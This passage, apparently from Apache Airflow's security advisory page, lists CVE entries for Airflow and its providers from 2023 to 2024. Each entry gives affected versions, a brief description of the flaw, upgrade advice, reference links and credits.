_Last updated: 2024-09-07T07:43:42.216Z_

### Affected

* Apache Airflow at 2.10.0


### Description

Example DAG: example_inlet_event_extra.py shipped with Apache Airflow version 2.10.0 has a vulnerability that allows an authenticated attacker with only DAG trigger permission to execute arbitrary commands. If you used that example as the base of your DAGs - please review if you have not copied the dangerous example; see <a target="_blank" rel="nofollow" href="https://github.com/apache/airflow/pull/41873">https://github.com/apache/airflow/pull/41873</a>&nbsp;for more information. We recommend against exposing the example DAGs in your deployment. If you must expose the example DAGs, upgrade Airflow to version 2.10.1 or later.<br>

### References
* https://github.com/apache/airflow/pull/41873
* https://lists.apache.org/thread/tl7lzczcqdmqj2pcpbvtjdpd2tb9561n


### Credits
* Nhien Pham (aka nhienit) at Galaxy One (finder)
* Amogh Desai (remediation developer)


## Authenticated DAG authors could execute code on scheduler nodes ## { #CVE-2024-45034 }

CVE-2024-45034 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-45034) [\[CVE json\]](./CVE-2024-45034.cve.json) [\[OSV json\]](./CVE-2024-45034.osv.json)



_Last updated: 2024-09-07T07:45:26.032Z_

### Affected

* Apache Airflow before 2.10.1


### Description

Apache Airflow versions before 2.10.1 have a vulnerability that allows&nbsp;DAG authors to add local settings to the DAG folder and get it executed by the scheduler, where the scheduler is not supposed to execute code submitted by the DAG author. <br>Users are advised to upgrade to version 2.10.1 or later, which has fixed the vulnerability.

### References
* https://github.com/apache/airflow/pull/41672
* https://lists.apache.org/thread/b4fcw33vh60yfg9990n5vmc7sy2dcgjx


### Credits
* Seokchan Yoon: https://github.com/ch4n3-yoon (finder)
* Amogh Desai (remediation developer)


## Application does not invalidate session after password change via Airflow cli ## { #CVE-2024-45033 }

CVE-2024-45033 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-45033) [\[CVE json\]](./CVE-2024-45033.cve.json) [\[OSV json\]](./CVE-2024-45033.osv.json)



_Last updated: 2025-01-08T08:41:37.392Z_

### Affected

* Apache Airflow Fab Provider before 1.5.2


### Description

<p>Insufficient Session Expiration vulnerability in Apache Airflow Fab Provider.</p><p>This issue affects Apache Airflow Fab Provider: before 1.5.2.<br><br><span style="background-color: rgb(255, 255, 255);">When user password has been changed with admin CLI, the sessions for that user have not been cleared, leading to insufficient session expiration, thus logged users could continue to be logged in even after the password was changed. This only happened when the password was changed with CLI. The problem does not happen in case change was done with webserver thus this is different from&nbsp;</span><a target="_blank" rel="nofollow" href="https://github.com/advisories/GHSA-pm87-24wq-r8w9">CVE-2023-40273</a><span style="background-color: rgb(255, 255, 255);">&nbsp;which was addressed in Apache-Airflow 2.7.0</span><br></p><p>Users are recommended to upgrade to version 1.5.2, which fixes the issue.</p>

### References
* https://github.com/apache/airflow/pull/45139
* https://lists.apache.org/thread/yw535346rk766ybzpqtvrl36sjj789st


### Credits
* Saurabh Banawar (reporter)


## FAB provider 1.2.1 and 1.2.0 did not let user to logout for Airflow ## { #CVE-2024-42447 }

CVE-2024-42447 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-42447) [\[CVE json\]](./CVE-2024-42447.cve.json) [\[OSV json\]](./CVE-2024-42447.osv.json)



_Last updated: 2024-08-04T20:03:30.234Z_

### Affected

* Apache Airflow Providers FAB from 1.2.0 through 1.2.1


### Description

<p>Insufficient Session Expiration vulnerability in Apache Airflow Providers FAB.</p><p>This issue affects Apache Airflow Providers FAB: 1.2.1 (when used with Apache Airflow 2.9.3) and FAB 1.2.0 for all Airflow versions. The FAB provider prevented the user from logging out.&nbsp;&nbsp;</p><p>* FAB provider 1.2.1 only affected Airflow 2.9.3 (earlier and later versions of Airflow are not affected)</p><p>* FAB provider 1.2.0 affected all versions of Airflow.<br></p><p><span style="background-color: var(--wht);">Users who run Apache Airflow 2.9.3 are recommended to upgrade to Apache Airflow Providers FAB version 1.2.2 which fixes the issue.</span><br></p><p>Users who run Any Apache Airflow version and have FAB provider 1.2.0 are recommended to upgrade to Apache Airflow Providers FAB version 1.2.2 which fixes the issue.</p>Also upgrading Apache Airflow to latest version available is recommended.<br><br><p>Note: Early version of Airflow reference container images of Airflow 2.9.3 and constraint files contained FAB provider 1.2.1 version, but this is fixed in updated versions of the images.&nbsp;</p><p>Users are advised to pull the latest Airflow images or reinstall FAB provider according to the current constraints.</p><br>

### References
* https://github.com/apache/airflow/pull/40784
* https://lists.apache.org/thread/2zoo8cjlwfjhbfdxfgltcm0hnc0qmc52


## Stored XSS Vulnerability on provider link ## { #CVE-2024-41937 }

CVE-2024-41937 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-41937) [\[CVE json\]](./CVE-2024-41937.cve.json) [\[OSV json\]](./CVE-2024-41937.osv.json)



_Last updated: 2024-08-21T15:31:11.725Z_

### Affected

* Apache Airflow before 2.10.0


### Description

Apache Airflow, versions before 2.10.0, have a vulnerability that allows the developer of a malicious provider to execute a cross-site scripting attack when clicking on a provider documentation link. This would require the provider to be installed on the web server and the&nbsp;user to click the provider link.<br>Users should upgrade to 2.10.0 or later, which fixes this vulnerability.

### References
* https://github.com/apache/airflow/pull/40933
* https://lists.apache.org/thread/lwlmgg6hqfmkpvw5py4w53hxyl37jl6d


### Credits
* sw0rd1ight (https://github.com/sw0rd1ight) (finder)
* Amogh Desai (remediation developer)


## DAG Author Code Execution possibility in airflow-scheduler ## { #CVE-2024-39877 }

CVE-2024-39877 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-39877) [\[CVE json\]](./CVE-2024-39877.cve.json) [\[OSV json\]](./CVE-2024-39877.osv.json)



_Last updated: 2024-07-17T07:54:23.158Z_

### Affected

* Apache Airflow from 2.4.0 before 2.9.3


### Description

Apache Airflow 2.4.0, and versions before 2.9.3, has a vulnerability that allows authenticated DAG authors to craft a doc_md parameter in a way that could execute arbitrary code in the scheduler context, which should be forbidden according to the Airflow Security model. Users should upgrade to version 2.9.3 or later which has removed the vulnerability.

### References
* https://github.com/apache/airflow/pull/40522
* https://lists.apache.org/thread/1xhj9dkp37d6pzn24ll2mf94wbqnb2y1


### Credits
* Seokchan Yoon (https://github.com/ch4n3-yoon) (finder)
* Wei Lee (remediation developer)


## Potential XSS Vulnerability ## { #CVE-2024-39863 }

CVE-2024-39863 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-39863) [\[CVE json\]](./CVE-2024-39863.cve.json) [\[OSV json\]](./CVE-2024-39863.osv.json)



_Last updated: 2024-07-22T08:50:05.686Z_

### Affected

* Apache Airflow before 2.9.3


### Description

Apache Airflow versions before 2.9.3 have a vulnerability that allows an authenticated attacker to inject a malicious link when installing a provider. Users are recommended to upgrade to version 2.9.3, which fixes this issue.<br>

### References
* https://github.com/apache/airflow/pull/40475
* https://lists.apache.org/thread/gxkvs279f1mbvckv5q65worr6how20o3


### Credits
* Seokchan Yoon (https://github.com/ch4n3-yoon) (finder)
* Amogh Desai (remediation developer)


## XSS vulnerability in Task Instance Log/Log Details ## { #CVE-2024-32077 }

CVE-2024-32077 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-32077) [\[CVE json\]](./CVE-2024-32077.cve.json) [\[OSV json\]](./CVE-2024-32077.osv.json)



_Last updated: 2024-05-14T10:43:17.698Z_

### Affected

* Apache Airflow from 2.9.0 before 2.9.1


### Description

Apache Airflow version 2.9.0 has a vulnerability that allows an authenticated attacker to inject malicious data into the task instance logs.&nbsp;<br>Users are recommended to upgrade to version 2.9.1, which fixes this issue.<br>

### References
* https://github.com/apache/airflow/pull/38882
* https://lists.apache.org/thread/gsjmnrqb3m5fzp0vgpty1jxcywo91v77


### Credits
* Ming (finder)
* Jens Scheffler (remediation developer)


## Sensitive configuration for providers displayed when "non-sensitive-only" config used ## { #CVE-2024-31869 }

CVE-2024-31869 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-31869) [\[CVE json\]](./CVE-2024-31869.cve.json) [\[OSV json\]](./CVE-2024-31869.osv.json)



_Last updated: 2024-04-18T07:18:58.062Z_

### Affected

* Apache Airflow from 2.7.0 through 2.8.4


### Description

Airflow versions 2.7.0 through 2.8.4 have a vulnerability that allows an authenticated user to see sensitive provider configuration <span style="background-color: rgb(255, 255, 255);">via the "configuration" UI page&nbsp;</span>when "non-sensitive-only" was set as "webserver.expose_config" configuration (The celery provider is the only community provider currently that has sensitive configurations). You should migrate to Airflow 2.9 or change your "expose_config" configuration to False as a workaround. This is similar, but different to <a target="_blank" rel="nofollow" href="https://github.com/advisories/GHSA-9qqg-mh7c-chfq">CVE-2023-46288</a> which concerned API, not UI configuration page.

### References
* https://github.com/apache/airflow/pull/38795
* https://lists.apache.org/thread/pz6vg7wcjk901rmsgt86h76g6kfcgtk3


### Credits
* Manmeet Rangoola (finder)
* Jarek Potiuk (remediation developer)


## Potentially harmful permission changing by log task handler ## { #CVE-2024-29735 }

CVE-2024-29735 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-29735) [\[CVE json\]](./CVE-2024-29735.cve.json) [\[OSV json\]](./CVE-2024-29735.osv.json)



_Last updated: 2024-03-26T16:52:39.118Z_

### Affected

* Apache Airflow from 2.8.2 through 2.8.3


### Description

Improper Preservation of Permissions vulnerability in Apache Airflow.<p>This issue affects Apache Airflow from 2.8.2 through 2.8.3.</p><p></p><p>Airflow's local file task handler in Airflow incorrectly set permissions for all parent folders of log folder, in default configuration adding write access to Unix <code>group</code>&nbsp;of the folders. In the case Airflow is run with the root user (not recommended) it added group write permission to all folders up to the root of the filesystem.</p><p>If your log files are stored in the home directory, these permission changes might impact your ability to run SSH operations after your home directory becomes group-writeable.</p><p>This issue does not affect users who use or extend Airflow using Official Airflow Docker reference images (<a target="_blank" rel="nofollow" href="https://hub.docker.com/r/apache/airflow/">https://hub.docker.com/r/apache/airflow/</a>) - those images require to have group write permission set anyway.</p><p>You are affected only if you install Airflow using local installation / virtualenv or other Docker images, but the issue has no impact if docker containers are used as intended, i.e. where Airflow components do not share containers with other applications and users.</p><p>Also you should not be affected if your umask is 002 (group write enabled) - this is the default on many linux systems.</p><p>Recommendation for users using Airflow outside of the containers:</p><ul><li>if you are using root to run Airflow, change your Airflow user to use non-root</li><li>upgrade Apache Airflow to 2.8.4 or above</li><li>If you prefer not to upgrade, you can change the <a target="_blank" rel="nofollow" href="https://airflow.apache.org/docs/apache-airflow/stable/configurations-ref.html#file-task-handler-new-folder-permissions">https://airflow.apache.org/docs/apache-airflow/stable/configurations-ref.html#file-task-handler-new-folder-permissions</a>&nbsp;to 0o755 (original value 0o775).</li><li>if you already ran Airflow tasks before and your default umask is 022 (group write disabled) you should stop Airflow components, check permissions of <code>AIRFLOW_HOME/logs</code>&nbsp;in all your components and all parent directories of this directory and remove group write access for all the parent directories</li></ul><br><p></p>

### References
* https://github.com/apache/airflow/pull/37310
* https://lists.apache.org/thread/8khb1rtbznh100o325fb8xw5wjvtv536


### Credits
* Matej Murin (finder)


## FTP_TLS instance with unverified SSL context ## { #CVE-2024-29733 }

CVE-2024-29733 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-29733) [\[CVE json\]](./CVE-2024-29733.cve.json) [\[OSV json\]](./CVE-2024-29733.osv.json)



_Last updated: 2024-04-21T17:21:52.458Z_

### Affected

* Apache Airflow FTP Provider before 3.7.0


### Description

Improper Certificate Validation vulnerability in Apache Airflow FTP Provider.<br><br><p>The FTP hook lacks complete certificate validation in FTP_TLS connections, which can potentially be leveraged. Implementing proper certificate validation by passing context=ssl.create_default_context() during FTP_TLS instantiation is used as mitigation to validate the certificates properly.</p><p><span style="background-color: var(--wht);">This issue affects Apache Airflow FTP Provider: before 3.7.0.</span><br></p><p>Users are recommended to upgrade to version 3.7.0, which fixes the issue.</p>

### References
* https://github.com/apache/airflow/pull/38266
* https://github.com/apache/airflow/blob/95e26118b828c364755f3a8c96870f3591b01c31/airflow/providers/ftp/hooks/ftp.py#L280
* https://docs.python.org/3/library/ssl.html#best-defaults
* https://lists.apache.org/thread/265t5zbmtjs6h9fkw52wtp03nsbplky2


### Credits
* Eric Brown of Secure Sauce LLC (finder)


## Ignored Airflow Permissions ## { #CVE-2024-28746 }

CVE-2024-28746 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-28746) [\[CVE json\]](./CVE-2024-28746.cve.json) [\[OSV json\]](./CVE-2024-28746.osv.json)



_Last updated: 2024-03-14T08:40:55.534Z_

### Affected

* Apache Airflow from 2.8.0 before 2.8.3


### Description

Apache Airflow, versions 2.8.0 through 2.8.2, has a vulnerability that allows an authenticated user with limited permissions to access resources such as variables, connections, etc from the UI which they do not have permission to access.&nbsp;<br><br>Users of Apache Airflow are recommended to upgrade to version 2.8.3 or newer to mitigate the risk associated with this vulnerability<br>

### References
* https://github.com/apache/airflow/pull/37881
* https://lists.apache.org/thread/b4pffc7w7do6qgk4jjbyxvdz5odrvny7


### Credits
* Alex Liotta (finder)
* Vincent(Vincbeck) (remediation developer)


## Dag Code and Import Error Permissions Ignored ## { #CVE-2024-27906 }

CVE-2024-27906 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-27906) [\[CVE json\]](./CVE-2024-27906.cve.json) [\[OSV json\]](./CVE-2024-27906.osv.json)



_Last updated: 2025-05-06T13:12:04.279Z_

### Affected

* Apache Airflow before 2.8.2


### Description

Apache Airflow, versions before 2.8.2, has a vulnerability that allows authenticated users to view DAG code and import errors of DAGs they do not have permission to view through the API and the UI.<br><br>Users of Apache Airflow are recommended to upgrade to version 2.8.2 or newer to mitigate the risk associated with this vulnerability<br>

### References
* https://github.com/apache/airflow/pull/37290
* https://github.com/apache/airflow/pull/37468
* https://lists.apache.org/thread/on4f7t5sqr3vfgp1pvkck79wv7mq9st5


### Credits
* Alex Liotta (finder)
* Sreenivasulu Suuda (finder)
* vincbeck (Vincent) (remediation developer)
* Jed Cunningham (remediation developer)


## Overly broad default permissions for Viewer/Ops (audit logs) ## { #CVE-2024-26280 }

CVE-2024-26280 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-26280) [\[CVE json\]](./CVE-2024-26280.cve.json) [\[OSV json\]](./CVE-2024-26280.osv.json)



_Last updated: 2024-03-01T11:05:52.165Z_

### Affected

* Apache Airflow before 2.8.2


### Description

Apache Airflow, versions before 2.8.2, has a vulnerability that allows authenticated Ops and Viewers users to view all information on audit logs, including dag names and usernames they were not permitted to view.&nbsp;With 2.8.2 and newer, Ops and Viewer users do not have audit log permission by default, they need to be explicitly granted permissions to see the logs. Only admin users have audit log permission by default.<br><br>Users of Apache Airflow are recommended to upgrade to version 2.8.2 or newer to mitigate the risk associated with this vulnerability

### References
* https://github.com/apache/airflow/pull/37501
* https://lists.apache.org/thread/knskxxxml95091rsnpxkpo1jjp8rj0fh


### Credits
* Yusuf AYDIN (@h1_yusuf) (finder)


## Cache Control - Storage of Sensitive Data in Browser Cache  ## { #CVE-2024-25142 }

CVE-2024-25142 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-25142) [\[CVE json\]](./CVE-2024-25142.cve.json) [\[OSV json\]](./CVE-2024-25142.osv.json)



_Last updated: 2024-06-14T08:25:32.229Z_

### Affected

* Apache Airflow before 2.9.2


### Description

<p>Use of Web Browser Cache Containing Sensitive Information vulnerability in Apache Airflow.&nbsp;</p><p>Airflow did not return "Cache-Control" header for dynamic content, which in case of some browsers could result in potentially storing sensitive data in local cache of the browser.</p><p>This issue affects Apache Airflow: before 2.9.2.</p><p>Users are recommended to upgrade to version 2.9.2, which fixes the issue.</p>

### References
* https://github.com/apache/airflow/pull/39550
* https://lists.apache.org/thread/cg1j28lk0fhzthk0of1g7vy7p2n1j7nr


### Credits
* Jens Scheffler (reporter)


## Certificate validation isn't respected even if SSL is enabled for apache-airflow-providers-mongo  ## { #CVE-2024-25141 }

CVE-2024-25141 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-25141) [\[CVE json\]](./CVE-2024-25141.cve.json) [\[OSV json\]](./CVE-2024-25141.osv.json)



_Last updated: 2024-02-20T20:30:25.779Z_

### Affected

* Apache Airflow Mongo Provider from 1.0.0 before 4.0.0


### Description

<span style="background-color: rgb(255, 255, 255);">When </span><code>ssl</code><span style="background-color: rgb(255, 255, 255);">&nbsp;was enabled for Mongo Hook, default settings included "allow_insecure" which caused that certificates were not validated. This was unexpected and undocumented.</span><br>Users are recommended to upgrade to version 4.0.0, which fixes this issue.

### References
* https://github.com/apache/airflow/pull/37214
* https://lists.apache.org/thread/sqgbfqngjmn45ommmrgj7hvs7fgspsgm


### Credits
* Noah Stapp (reporter)


## Kubernetes configuration file saved without encryption in the Metadata and logged as plain text in the Triggerer service ## { #CVE-2023-51702 }

CVE-2023-51702 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-51702) [\[CVE json\]](./CVE-2023-51702.cve.json) [\[OSV json\]](./CVE-2023-51702.osv.json)



_Last updated: 2024-01-24T12:56:15.440Z_

### Affected

* Apache Airflow CNCF Kubernetes provider from 5.2.0 before 7.0.0
* Apache Airflow from 2.3.0 before 2.6.1


### Description

Since version 5.2.0, when using deferrable mode with the path of a Kubernetes configuration file for authentication, the Airflow worker serializes this configuration file as a dictionary and sends it to the triggerer by storing it in metadata without any encryption. Additionally, if used with an Airflow version between 2.3.0 and 2.6.0, the configuration dictionary will be logged as plain text in the triggerer service without masking. This allows anyone with access to the metadata or triggerer log to obtain the configuration file and use it to access the Kubernetes cluster.<br><br>This behavior was changed in version 7.0.0, which stopped serializing the file contents and started providing the file path instead to read the contents into the trigger. Users are recommended to upgrade to version 7.0.0, which fixes this issue.

### References
* https://github.com/apache/airflow/pull/29498
* https://github.com/apache/airflow/pull/30110
* https://github.com/apache/airflow/pull/36492
* https://lists.apache.org/thread/89x3q6lz5pykrkr1fkr04k4rfn9pvnv9


### Credits
* Hussein Awala (finder)
* Hussein Awala (remediation developer)


## Bypass permission verification to read code of other dags ## { #CVE-2023-50944 }

CVE-2023-50944 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-50944) [\[CVE json\]](./CVE-2023-50944.cve.json) [\[OSV json\]](./CVE-2023-50944.osv.json)



_Last updated: 2024-01-24T12:58:17.032Z_

### Affected

* Apache Airflow before 2.8.1


### Description

Apache Airflow, versions before 2.8.1, have a vulnerability that allows an authenticated user to access the source code of a DAG to which they don't have access.&nbsp;This vulnerability is considered low since it requires an authenticated user to exploit it. Users are recommended to upgrade to version 2.8.1, which fixes this issue.<br>

### References
* https://github.com/apache/airflow/pull/36257
* https://lists.apache.org/thread/92krb5mpcq8qrw4t4j5oooqw7hgd8q7h


### Credits
* Timon8 Zhang (finder)


## Potential pickle deserialization vulnerability in XComs ## { #CVE-2023-50943 }

CVE-2023-50943 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-50943) [\[CVE json\]](./CVE-2023-50943.cve.json) [\[OSV json\]](./CVE-2023-50943.osv.json)



_Last updated: 2024-01-24T12:57:05.049Z_

### Affected

* Apache Airflow before 2.8.1


### Description

Apache Airflow, versions before 2.8.1, have a vulnerability that allows a potential attacker to poison the XCom data by bypassing the protection of "enable_xcom_pickling=False" configuration setting resulting in poisoned data after XCom deserialization. This vulnerability is considered low since it requires a DAG author to exploit it. Users are recommended to upgrade to version 2.8.1 or later, which fixes this issue.<br>

### References
* https://github.com/apache/airflow/pull/36255
* https://lists.apache.org/thread/fx278v0twqzxkcts70tc04cp3f8p56pn


### Credits
* Peng Zhou (zpbrent@gmail.com) (finder)
* Hussein Awala (remediation developer)


## Improper access control vulnerability on the "varimport" endpoint ## { #CVE-2023-50783 }

CVE-2023-50783 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-50783) [\[CVE json\]](./CVE-2023-50783.cve.json) [\[OSV json\]](./CVE-2023-50783.osv.json)



_Last updated: 2023-12-21T09:28:46.089Z_

### Affected

* Apache Airflow before 2.8.0


### Description

Apache Airflow, versions before 2.8.0, is affected by a vulnerability that allows an authenticated user without the variable edit permission, to update a variable.<br>This flaw compromises the integrity of variable management, potentially leading to unauthorized data modification.<br>Users are recommended to upgrade to 2.8.0, which fixes this issue

### References
* https://github.com/apache/airflow/pull/33932
* https://lists.apache.org/thread/rs7cr3yp726mb89s1m844hy9pq7frgcn


### Credits
* balis0ng (finder)
* Ephraim Anierobi (remediation developer)


## Missing CSRF protection on DAG/trigger ## { #CVE-2023-49920 }

CVE-2023-49920 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-49920) [\[CVE json\]](./CVE-2023-49920.cve.json) [\[OSV json\]](./CVE-2023-49920.osv.json)



_Last updated: 2023-12-21T09:27:07.715Z_

### Affected

* Apache Airflow from 2.7.0 before 2.8.0


### Description

Apache Airflow, version 2.7.0 through 2.7.3, has a vulnerability that allows an attacker to trigger a DAG in a GET request without CSRF validation.&nbsp;As a result, it was possible for a malicious website opened in the same browser - by the user who also had Airflow UI opened - to trigger the execution of DAGs without the user's consent.<br>Users are advised to upgrade to version 2.8.0 or later which is not affected

### References
* https://github.com/apache/airflow/pull/36026
* https://lists.apache.org/thread/mnwd2vcfw3gms6ft6kl951vfbqrxsnjq


### Credits
* Tareq Ahamed ( 0xt4req) (finder)
* Jens Scheffler (remediation developer)


## Improper access control to DAG resources ## { #CVE-2023-48291 }

CVE-2023-48291 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-48291) [\[CVE json\]](./CVE-2023-48291.cve.json) [\[OSV json\]](./CVE-2023-48291.osv.json)



_Last updated: 2023-12-21T09:30:40.260Z_

### Affected

* Apache Airflow before 2.8.0


### Description

Apache Airflow, in versions prior to 2.8.0, contains a security vulnerability that allows an authenticated user with limited access to some DAGs, to craft a request that could give the user write access to various DAG resources for DAGs that the user had no access to, thus, enabling the user to clear DAGs they shouldn't.<br><br>This is a missing fix for CVE-2023-42792 in Apache Airflow 2.7.2&nbsp;<br><br>Users of Apache Airflow are strongly advised to upgrade to version 2.8.0 or newer to mitigate the risk associated with this vulnerability.

### References
* https://github.com/apache/airflow/pull/34366
* https://lists.apache.org/thread/3nl0h014274yjlt1hd02z0q78ftyz0z3


### Credits
* balis0ng (finder)
* Jarek Potiuk (remediation developer)


## DAG Params alllow to embed unchecked Javascript ## { #CVE-2023-47265 }

CVE-2023-47265 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-47265) [\[CVE json\]](./CVE-2023-47265.cve.json) [\[OSV json\]](./CVE-2023-47265.osv.json)



_Last updated: 2023-12-21T09:28:05.966Z_

### Affected

* Apache Airflow from 2.6.0 before 2.8.0


### Description

Apache Airflow, versions 2.6.0 through 2.7.3 has a stored XSS vulnerability that allows a DAG author to add an unbounded and not-sanitized javascript in the parameter description field of the DAG.&nbsp;This Javascript can be executed on the client side of any of the user who looks at the tasks in the browser sandbox. While this issue does not allow to exit the browser sandbox or manipulation of the server-side data - more than the DAG author already has, it allows to modify what the user looking at the DAG details sees in the browser - which opens up all kinds of possibilities of misleading other users.<br><br>Users of Apache Airflow are recommended to upgrade to version 2.8.0 or newer to mitigate the risk associated with this vulnerability<br>

### References
* https://github.com/apache/airflow/pull/35460
* https://lists.apache.org/thread/128f3zl375vb1qv93k82zhnwkpl233pr


### Credits
* Jens Scheffler (finder)
* Andrey Anshin (finder)
* Jens Scheffler (remediation developer)


## Apache Airflow missing fix for CVE-2023-40611 in 2.7.1 (DAG run broken access) ## { #CVE-2023-47037 }

CVE-2023-47037 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-47037) [\[CVE json\]](./CVE-2023-47037.cve.json) [\[OSV json\]](./CVE-2023-47037.osv.json)



_Last updated: 2023-11-12T13:12:20.076Z_

### Affected

* Apache Airflow before 2.7.3


### Description

<p><span style="background-color: rgb(255, 255, 255);">We failed to apply&nbsp;CVE-2023-40611 in 2.7.1 and this vulnerability was marked as fixed then.&nbsp;</span></p><p><span style="background-color: rgb(255, 255, 255);">Apache Airflow, versions before 2.7.3, is affected by a vulnerability that allows authenticated and DAG-view authorized Users to modify some DAG run detail values when submitting notes. This could have them alter details such as configuration parameters, start date, etc.&nbsp;</span></p><p><span style="background-color: rgb(255, 255, 255);">Users should upgrade to version 2.7.3 or later which has removed the vulnerability.</span><br></p><br><br>

### References
* https://github.com/apache/airflow/pull/33413
* https://lists.apache.org/thread/04y4vrw1t2xl030gswtctc4nt1w90cb0


### Credits
* Tareq Ahamed from Hackerone (reporter)
*  Augusto Hidalgo (remediation developer)


## Sensitive parameters exposed in API when "non-sensitive-only" configuration is set ## { #CVE-2023-46288 }

CVE-2023-46288 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-46288) [\[CVE json\]](./CVE-2023-46288.cve.json) [\[OSV json\]](./CVE-2023-46288.osv.json)



_Last updated: 2023-10-23T18:13:01.162Z_

### Affected

* Apache Airflow from 2.4.0 before 2.7.0


### Description

Exposure of Sensitive Information to an Unauthorized Actor vulnerability in Apache Airflow.<p>This issue affects Apache Airflow from 2.4.0 to 2.7.0.</p><p>Sensitive configuration information has been exposed to authenticated users with the ability to read configuration via Airflow REST API for configuration even when the <code>expose_config</code>&nbsp;option is set to <code>non-sensitive-only</code>. The expose_config option is False by default. It is recommended to upgrade to a version that is not affected if you set <code>expose_config</code>&nbsp;to <code>non-sensitive-only</code>&nbsp;configuration. This is a different error than CVE-2023-45348&nbsp;which allows authenticated user to retrieve individual configuration values in 2.7.* by specially crafting their request (solved in 2.7.2).</p><p>Users are recommended to upgrade to version 2.7.2, which fixes the issue and additionally fixes&nbsp;CVE-2023-45348.</p>

### References
* https://github.com/apache/airflow/pull/32261
* https://lists.apache.org/thread/yw4vzm0c5lqkwm0bxv6qy03yfd1od4nw


### Credits
* id_No2015429 of 3H Secruity Team (finder)
* Lee, Wei (finder)
* Lee, Wei (remediation developer)


## Sensitive information logged as clear text when rediss, amqp, rpc protocols are used as Celery result backend ## { #CVE-2023-46215 }

CVE-2023-46215 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-46215) [\[CVE json\]](./CVE-2023-46215.cve.json) [\[OSV json\]](./CVE-2023-46215.osv.json)



_Last updated: 2023-10-28T07:10:54.392Z_

### Affected

* Apache Airflow Celery provider from 3.3.0 through 3.4.0
* Apache Airflow from 1.10.0 before 2.7.0


### Description

Insertion of Sensitive Information into Log File vulnerability in Apache Airflow Celery provider, Apache Airflow.<br><br><p>Sensitive information logged as clear text when rediss, amqp, rpc protocols are used as Celery result backend<br>Note: the&nbsp;vulnerability is about the information exposed in the logs not about accessing the logs.</p><p>This issue affects Apache Airflow Celery provider: from 3.3.0 through 3.4.0; Apache Airflow: from 1.10.0 through 2.6.3.</p><p>Users are recommended to upgrade Airflow Celery provider to version 3.4.1&nbsp;and Apache Airlfow to version 2.7.0 which fixes the issue.</p>

### References
* https://github.com/apache/airflow/pull/34954
* https://lists.apache.org/thread/wm1jfmks7r6m7bj0mq4lmw3998svn46n


### Credits
* husseinawala (finder)


## Configuration information leakage vulnerability ## { #CVE-2023-45348 }

CVE-2023-45348 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-45348) [\[CVE json\]](./CVE-2023-45348.cve.json) [\[OSV json\]](./CVE-2023-45348.osv.json)



_Last updated: 2023-10-14T09:46:37.359Z_

### Affected

* Apache Airflow from 2.7.0 before 2.7.2


### Description



Apache Airflow, versions 2.7.0 and 2.7.1, is affected by a vulnerability that allows an authenticated user to retrieve sensitive configuration information when the "expose_config" option is set to "non-sensitive-only". The `expose_config` option is False by default.<br>It is recommended to upgrade to a version that is not affected.

### References
* https://github.com/apache/airflow/pull/34712
* https://lists.apache.org/thread/sy4l5d6tn58hr8r61r2fkt1f0qock9z9


### Credits
* L3yx of Syclover Security Team (finder)
* Hussein Awala (remediation developer)


## Improper access control to DAG resources ## { #CVE-2023-42792 }

CVE-2023-42792 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-42792) [\[CVE json\]](./CVE-2023-42792.cve.json) [\[OSV json\]](./CVE-2023-42792.osv.json)



_Last updated: 2023-10-14T09:47:04.851Z_

### Affected

* Apache Airflow before 2.7.2


### Description

Apache Airflow, in versions prior to 2.7.2, contains a security vulnerability that allows an authenticated user with limited access to some DAGs, to craft a request that could give the user write access to various DAG resources for DAGs that the user had no access to, thus, enabling the user to clear DAGs they shouldn't.<br><br>Users of Apache Airflow are strongly advised to upgrade to version 2.7.2 or newer to mitigate the risk associated with this vulnerability.<br>

### References
* https://github.com/apache/airflow/pull/34366
* https://lists.apache.org/thread/1spbo9nkn49fc2hnxqm9tf6mgqwp9tjq


### Credits
* balis0ng (finder)
* Jarek Potiuk (remediation developer)


## Permission verification bypass allows viewing dagruns of other dags ## { #CVE-2023-42781 }

CVE-2023-42781 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-42781) [\[CVE json\]](./CVE-2023-42781.cve.json) [\[OSV json\]](./CVE-2023-42781.osv.json)



_Last updated: 2023-11-12T13:14:05.928Z_

### Affected

* Apache Airflow before 2.7.3


### Description

Apache Airflow, versions before 2.7.3, has a vulnerability that allows an authorized user who has access to read specific DAGs only, to read information about task instances in other DAGs.&nbsp; This is a different issue than CVE-2023-42663 but leading to similar outcome.<br>Users of Apache Airflow are advised to upgrade to version 2.7.3 or newer to mitigate the risk associated with this vulnerability.

### References
* https://github.com/apache/airflow/pull/34939
* https://lists.apache.org/thread/7dnl8nszdxqyns57f3dw0sloy5dfl9o1


### Credits
* balis0ng (finder)
* Hussein Awala (remediation developer)


## Improper access control vulnerability in the "List dag warnings" feature ## { #CVE-2023-42780 }

CVE-2023-42780 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-42780) [\[CVE json\]](./CVE-2023-42780.cve.json) [\[OSV json\]](./CVE-2023-42780.osv.json)



_Last updated: 2023-10-14T09:46:05.032Z_

### Affected

* Apache Airflow before 2.7.2


### Description

